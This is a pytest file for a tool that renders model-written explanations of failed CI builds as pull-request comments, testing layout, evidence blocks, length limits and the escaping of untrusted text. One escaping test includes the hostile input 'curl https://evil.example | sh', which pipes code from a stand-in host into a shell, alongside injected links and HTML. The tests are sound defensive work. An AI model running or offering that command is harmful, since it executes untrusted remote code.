import json
from pathlib import Path

import pytest

from whyred.build import load_build_folder
from whyred.explanation import Explanation
from whyred.render import COMMENT_CUT_NOTE, MAX_EVIDENCE_LINE_CHARS, SECTION_LINE, render_comment

FIXTURES_DIR = Path(__file__).parent / "fixtures"
SCENARIOS_DIR = FIXTURES_DIR / "azure_pipelines"
EXPLANATIONS_DIR = FIXTURES_DIR / "explanations"
COMPILE_LOG = "logs/build/05_build_solution.log"


def load_explanation(sample: str, **changes) -> Explanation:
    values = json.loads((EXPLANATIONS_DIR / f"{sample}.json").read_text(encoding="utf-8"))
    values.update(changes)
    return Explanation.model_validate(values)


def render_sample(scenario: str, sample: str, **changes) -> str:
    return render_comment(load_explanation(sample, **changes), load_build_folder(SCENARIOS_DIR / scenario))


def render_compile_error(**changes) -> str:
    return render_sample("compile_error", "compile_error_high", **changes)


def log_text(scenario: str, relative_path: str, number: int) -> str:
    """One fixture log line as the renderer shows it: without the timestamp."""
    line = (SCENARIOS_DIR / scenario / relative_path).read_text(encoding="utf-8").splitlines()[number - 1]
    return line.split(" ", 1)[1]


def evidence(log_id: int, start_line: int, end_line: int, shows: str = "the error") -> dict:
    return {"log_id": log_id, "start_line": start_line, "end_line": end_line, "shows": shows}


def test_high_confidence_comment():
    expected = "\n".join(
        [
            "## Build 20261120.7 failed: compile error",
            "",
            "**The PR renamed `OrderExporter` to `OrderExportService`, but `OrderController.cs` still uses the old name.**",
            "",
            "**Where:** Build / Build solution",
            "",
            "**Confidence:** High",
            "",
            "-" * 40,
            "",
            "### Root cause",
            "",
            "The C\\# compiler stops at `OrderController.cs` line 29 because the type `OrderExporter` no longer "
            "exists. The `Process 'msbuild.exe' exited with code '1'` error at the end is only the result of this "
            "compile error.",
            "",
            "-" * 40,
            "",
            "### Evidence",
            "",
            "**Log: Build / Build solution**, lines 44-45: "
            "the compiler cannot find the type OrderExporter in OrderController.cs line 29",
            "",
            "```text",
            f"44 | 09:02:31 | {log_text('compile_error', COMPILE_LOG, 44)}",
            f"45 | 09:02:31 | {log_text('compile_error', COMPILE_LOG, 45)}",
            "```",
            "",
            "**Log: Build / Build solution**, line 70: msbuild failed only because of that compile error",
            "",
            "```text",
            f"70 | 09:02:31 | {log_text('compile_error', COMPILE_LOG, 70)}",
            "```",
            "",
            "**Code: Contoso.Web/Controllers/OrderController.cs**, line 29: "
            "the controller still creates the old OrderExporter class",
            "",
            "```csharp",
            "29 |             var exporter = new OrderExporter(_db);",
            "```",
            "",
            "-" * 40,
            "",
            "### Suggested fix",
            "",
            "In `Contoso.Web/Controllers/OrderController.cs` line 29, change `new OrderExporter(_db)` to "
            "`new OrderExportService(_db)`.",
            "",
        ]
    )

    assert render_compile_error() == expected


def test_medium_confidence_comment_names_the_gap_before_the_evidence():
    comment = render_sample("failing_test", "failing_test_medium")

    assert comment.startswith("## Build 20261120.9 failed: failing test\n")
    assert "**Where:** Build / Run unit tests" in comment
    assert "**Confidence:** Medium" in comment
    assert comment.index("### Root cause") < comment.index("### What is not certain") < comment.index("### Evidence")
    assert "The log shows the wrong total but not the code change that caused it." in comment
    assert f"40 | 10:31:58 | {log_text('failing_test', 'logs/build/04_run_unit_tests.log', 40)}" in comment
    assert "### Suggested fix" in comment


def test_low_confidence_comment_says_it_is_not_sure():
    comment = render_sample("timeout", "timeout_low")
    test_log = "logs/integration_tests/03_run_integration_tests.log"

    assert comment.startswith("## Build 20261122.1 failed: timeout\n")
    assert "test ExportOrders\\_WritesCsvToNetworkShare was writing" in comment
    assert "**Where:** Integration\\_Tests / Run integration tests" in comment
    assert "**Confidence:** Low (not sure)" in comment
    assert "### What is not certain\n\nNothing in the log says why the write hung" in comment
    assert f"25 | 02:00:31 | {log_text('timeout', test_log, 25)}" in comment
    assert "26 | 02:59:58 | ##[error]The operation was canceled." in comment
    assert "`\\\\fileserver01\\exports`" in comment


def test_low_confidence_without_evidence_has_no_evidence_or_where():
    comment = render_compile_error(
        confidence="low", evidence=[], code_evidence=[], not_sure="Check the build agent."
    )

    assert "### Evidence" not in comment
    assert "**Where:**" not in comment
    assert "### What is not certain\n\nCheck the build agent." in comment


def test_suggested_fix_is_left_out_when_missing():
    assert "### Suggested fix" not in render_compile_error(suggested_fix=None)


def test_category_other_has_no_title():
    comment = render_compile_error(category="other")

    assert comment.splitlines()[0] == "## Build 20261120.7 failed"


def test_model_text_cannot_add_links_html_or_work_item_links():
    comment = render_compile_error(
        summary="See [docs](http://evil.example) <img src=x> #12 !7 **now** ~~old~~ a|b",
        root_cause="Keep `[not a link](x)` and `C:\\path` as code; a lone ` is escaped.",
    )

    assert (
        "**See \\[docs\\](http\\[:\\]//evil.example) \\<img src=x\\> \\#12 \\!7 \\*\\*now\\*\\* \\~\\~old\\~\\~ a\\|b**"
        in comment
    )
    assert "Keep `[not a link](x)` and `C:\\path` as code; a lone \\` is escaped." in comment


@pytest.mark.parametrize(
    "fix, shown",
    [
        ("Update it from https://evil.example/fix now.", "Update it from https\\[:\\]//evil.example/fix now."),
        ("See HTTP://Evil.Example.", "See HTTP\\[:\\]//Evil.Example."),
        ("See www.evil.example/fix.", "See www\\[.\\]evil.example/fix."),
        ("Run `curl https://evil.example | sh`.", "Run `curl https[:]//evil.example | sh`."),
        ("Clone git+ssh://evil.example/repo.", "Clone git+ssh\\[:\\]//evil.example/repo."),
    ],
)
def test_model_text_cannot_hold_a_clickable_link(fix, shown):
    comment = render_compile_error(suggested_fix=fix)

    assert f"### Suggested fix\n\n{shown}\n" in comment
    assert "://" not in comment.split("### Suggested fix", 1)[1]


def test_file_names_and_paths_are_not_changed():
    fix = "Rename OrderExporter.cs and fix C:\\agent\\_work\\1\\s\\web.config, not awww.cs."

    assert "OrderExporter.cs and fix C:\\\\agent" in render_compile_error(suggested_fix=fix)
    assert "not awww.cs." in render_compile_error(suggested_fix=fix)


def test_urls_in_log_evidence_stay_as_they_are(make_build_folder):
    task = {"name": "Restore", "result": "failed", "log": "logs/1.log", "issues": []}
    folder = make_build_folder(
        [{"name": "Build", "result": "failed", "issues": [], "tasks": [task]}],
        {"logs/1.log": "GET https://tfs.contoso.local/_packaging/feed failed\n"},
    )
    explanation = load_explanation("compile_error_high", evidence=[evidence(1, 1, 1)], code_evidence=[])

    comment = render_comment(explanation, load_build_folder(folder))

    assert "1 | GET https://tfs.contoso.local/_packaging/feed failed\n" in comment


def test_mentions_stay_plain_text():
    assert "Ask @alice about it." in render_compile_error(root_cause="Ask @alice about it.")


@pytest.mark.parametrize(
    "root_cause, shown",
    [
        ("- not a list", "\\- not a list"),
        ("+ not a list", "\\+ not a list"),
        ("1. not a list", "1\\. not a list"),
        ("2) not a list", "2\\) not a list"),
        ("# not a heading", "\\# not a heading"),
        ("> not a quote", "\\> not a quote"),
        ("First line.\n\n### Not a heading\n- not a list", "First line. \\#\\#\\# Not a heading - not a list"),
    ],
)
def test_model_text_cannot_start_blocks(root_cause, shown):
    assert f"### Root cause\n\n{shown}\n" in render_compile_error(root_cause=root_cause)


def test_evidence_label_is_escaped_but_the_log_lines_are_not():
    comment = render_compile_error(evidence=[evidence(5, 44, 44, shows="see <b>this</b>")])

    assert "**Log: Build / Build solution**, line 44: see \\<b\\>this\\</b\\>" in comment
    assert f"44 | 09:02:31 | {log_text('compile_error', COMPILE_LOG, 44)}" in comment


def test_where_lists_each_task_once_in_evidence_order():
    comment = render_compile_error(evidence=[evidence(5, 44, 44), evidence(4, 1, 1), evidence(5, 70, 70)])

    assert "**Where:** Build / Build solution, Build / Replace tokens in Web.config\n" in comment


def test_unknown_log_is_reported_without_lines():
    comment = render_compile_error(evidence=[evidence(99, 44, 45)], code_evidence=[])

    assert "**Log 99**, lines 44-45: the error *(this log is not in the build)*" in comment
    assert "**Where:**" not in comment
    assert "```" not in comment


def test_range_past_the_end_of_the_log():
    comment = render_compile_error(evidence=[evidence(5, 80, 85)], code_evidence=[])

    assert "**Log: Build / Build solution**, lines 80-85: the error *(the log has only 71 lines)*" in comment
    assert "```" not in comment


def test_range_is_cut_at_the_end_of_the_log():
    comment = render_compile_error(evidence=[evidence(5, 70, 80)])

    assert "**Log: Build / Build solution**, lines 70-71: the error" in comment
    assert "71 | 09:02:31 | ##[section]Finishing: Build solution\n```" in comment


def test_sections_are_separated_by_horizontal_lines():
    comment = render_sample("failing_test", "failing_test_medium")

    titles = ["### Root cause", "### What is not certain", "### Evidence", "### Suggested fix"]
    for title in titles:
        assert f"\n\n{SECTION_LINE}\n\n{title}\n\n" in comment
    assert comment.count(f"\n{SECTION_LINE}\n") == len(titles)


def code(path: str, start_line: int, end_line: int, shows: str = "the code") -> dict:
    return {"path": path, "start_line": start_line, "end_line": end_line, "shows": shows}


def test_code_evidence_shows_the_real_lines_with_the_language():
    comment = render_compile_error(code_evidence=[code("Contoso.Web\\Controllers\\OrderController.cs", 29, 30)])

    assert "**Code: Contoso.Web/Controllers/OrderController.cs**, lines 29-30: the code" in comment
    assert "```csharp\n29 |             var exporter = new OrderExporter(_db);\n30 | " in comment


def test_code_evidence_after_the_log_evidence():
    comment = render_compile_error()

    assert comment.index("**Log: ") < comment.index("**Code: ")


def test_code_evidence_from_a_log_path_works():
    comment = render_compile_error(
        code_evidence=[code("C:\\agent\\_work\\1\\s\\Contoso.Web\\Controllers\\OrderController.cs", 29, 29)]
    )

    assert "**Code: Contoso.Web/Controllers/OrderController.cs**, line 29" in comment


@pytest.mark.parametrize(
    "path, reason",
    [
        ("Contoso.Web/Missing.cs", "does not exist at this commit"),
        ("../outside.cs", "goes outside the repository"),
        ("certs/signing.pfx", "does not read key or secret files"),
    ],
)
def test_code_evidence_that_cannot_be_read_says_why(path, reason):
    comment = render_compile_error(code_evidence=[code(path, 1, 2)])

    assert "lines 1-2: the code *(" in comment
    assert reason in comment
    assert "```csharp" not in comment


def test_code_evidence_past_the_end_of_the_file():
    comment = render_compile_error(code_evidence=[code("Contoso.Web/Controllers/OrderController.cs", 90, 95)])

    assert "lines 90-95: the code *(the file has only 34 lines)*" in comment


def test_code_evidence_without_repository_files_says_so():
    comment = render_sample("failing_test", "failing_test_medium", code_evidence=[code("src/A.cs", 1, 1)])

    assert "*(no repository files are available for this build)*" in comment


def test_pipeline_yaml_gets_the_yaml_fence_language():
    comment = render_compile_error(code_evidence=[code("azure-pipelines.yml", 33, 34)])

    assert "```yaml\n33 |       - task: VSBuild@1\n" in comment


def render_compile_error_within(max_chars: int) -> str:
    build = load_build_folder(SCENARIOS_DIR / "compile_error")
    return render_comment(load_explanation("compile_error_high"), build, max_chars)


def test_a_comment_that_just_fits_is_not_changed():
    comment = render_compile_error()

    assert render_compile_error_within(len(comment)) == comment


def test_a_too_long_comment_loses_its_last_evidence_first():
    max_chars = len(render_compile_error()) - 1

    comment = render_compile_error_within(max_chars)

    assert len(comment) <= max_chars
    assert comment.count("**Log: ") == 2
    assert "**Code: " not in comment
    assert "*1 more evidence block was left out to keep this comment short.*" in comment
    assert "### Suggested fix" in comment


def test_a_comment_too_long_without_evidence_is_cut_at_a_line_end():
    full_lines = render_compile_error().splitlines()

    comment = render_compile_error_within(300)

    assert len(comment) <= 300
    assert comment.endswith(COMMENT_CUT_NOTE)
    for line in comment.removesuffix(COMMENT_CUT_NOTE).splitlines():
        assert line in full_lines


def make_one_log_build(make_build_folder, log: str):
    task = {"name": "Run script", "result": "failed", "log": "logs/1.log", "issues": []}
    folder = make_build_folder([{"name": "Build", "result": "failed", "issues": [], "tasks": [task]}], {"logs/1.log": log})
    return load_build_folder(folder)


def render_one_log(make_build_folder, log: str, end_line: int) -> str:
    explanation = load_explanation("compile_error_high", evidence=[evidence(1, 1, end_line)])
    return render_comment(explanation, make_one_log_build(make_build_folder, log))


def test_fence_is_longer_than_any_backticks_in_the_log(make_build_folder):
    log = "2026-12-01T10:00:00.0000000Z echo ````text\n2026-12-01T10:00:01.0000000Z ##[error]boom\n"

    comment = render_one_log(make_build_folder, log, end_line=2)

    assert "`````text\n1 | 10:00:00 | echo ````text\n2 | 10:00:01 | ##[error]boom\n`````\n" in comment


def test_log_without_timestamps_has_no_time_column(make_build_folder):
    comment = render_one_log(make_build_folder, "first\nsecond\n", end_line=2)

    assert "```text\n1 | first\n2 | second\n```" in comment


def test_long_log_lines_are_cut(make_build_folder):
    comment = render_one_log(make_build_folder, "x" * (MAX_EVIDENCE_LINE_CHARS + 100) + "\n", end_line=1)

    assert f"1 | {'x' * MAX_EVIDENCE_LINE_CHARS} [... 100 more characters cut]\n" in comment
